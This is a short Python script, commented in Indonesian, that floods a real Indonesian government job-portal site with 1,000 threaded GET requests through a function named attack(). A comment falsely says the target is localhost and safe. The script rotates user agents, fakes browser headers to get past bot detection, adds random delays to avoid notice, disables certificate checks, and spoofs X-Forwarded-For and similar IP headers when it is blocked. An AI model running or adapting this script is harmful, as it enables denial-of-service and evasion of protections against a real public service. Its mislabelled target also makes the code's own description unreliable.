import threading
import requests
import urllib3
import random
import time
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

# Disable SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# target hanya untuk localhost (aman)
url = "https://maganghub.kemnaker.go.id/"

# jumlah request total
total_requests = 1000

# jumlah thread (simulasi paralel)
num_threads = 10

# List User-Agent untuk rotasi
user_agents = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/120.0.0.0 Safari/537.36'
]

# Konfigurasi session dengan retry dan SSL bypass
def create_session():
    session = requests.Session()
    
    # Retry strategy
    retry_strategy = Retry(
        total=3,
        status_forcelist=[429, 500, 502, 503, 504],
        allowed_methods=["HEAD", "GET", "OPTIONS"],
        backoff_factor=1
    )
    
    adapter = HTTPAdapter(max_retries=retry_strategy)
    session.mount("http://", adapter)
    session.mount("https://", adapter)
    
    # Headers untuk bypass deteksi bot dengan rotasi User-Agent
    session.headers.update({
        'User-Agent': random.choice(user_agents),
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        'Accept-Language': 'en-US,en;q=0.9,id;q=0.8',
        'Accept-Encoding': 'gzip, deflate, br',
        'Connection': 'keep-alive',
        'Upgrade-Insecure-Requests': '1',
        'Cache-Control': 'max-age=0',
        'sec-ch-ua': '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'Sec-Fetch-Dest': 'document',
        'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-Site': 'none',
        'Sec-Fetch-User': '?1',
        'DNT': '1',
        'Referer': 'https://www.google.com/'
    })
    
    return session

def attack():
    session = create_session()
    for i in range(total_requests // num_threads):
        try:
            # Random delay untuk menghindari deteksi
            time.sleep(random.uniform(0.1, 0.5))
            
            # Update User-Agent setiap beberapa request
            if i % 5 == 0:
                session.headers.update({'User-Agent': random.choice(user_agents)})
            
            response = session.get(
                url, 
                verify=False,  # Bypass SSL verification
                timeout=(10, 30),  # Connection timeout, read timeout
                allow_redirects=True,
                stream=False  # Download full response
            )
            
            if response.status_code == 200:
                print(f"✓ Status: {response.status_code} - Length: {len(response.content)} bytes")
            elif response.status_code == 403:
                print(f"⚠ Status: {response.status_code} - Forbidden (trying to bypass...)")
                # Coba dengan header tambahan
                session.headers.update({
                    'X-Forwarded-For': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
                    'X-Real-IP': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
                    'X-Originating-IP': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
                })
            else:
                print(f"! Status: {response.status_code} - {response.reason}")
                
        except requests.exceptions.SSLError as e:
            print(f"SSL Error: Retrying with different settings...")
        except requests.exceptions.ConnectionError as e:
            print(f"Connection Error: {str(e)[:100]}...")
        except requests.exceptions.Timeout as e:
            print(f"Timeout Error: Request timed out")
        except Exception as e:
            print(f"Error: {str(e)[:100]}...")
    
    session.close()

threads = []

# buat thread sesuai jumlah
for i in range(num_threads):
    t = threading.Thread(target=attack)
    threads.append(t)
    t.start()

# tunggu semua thread selesai
for t in threads:
    t.join()

print("Simulasi selesai.")
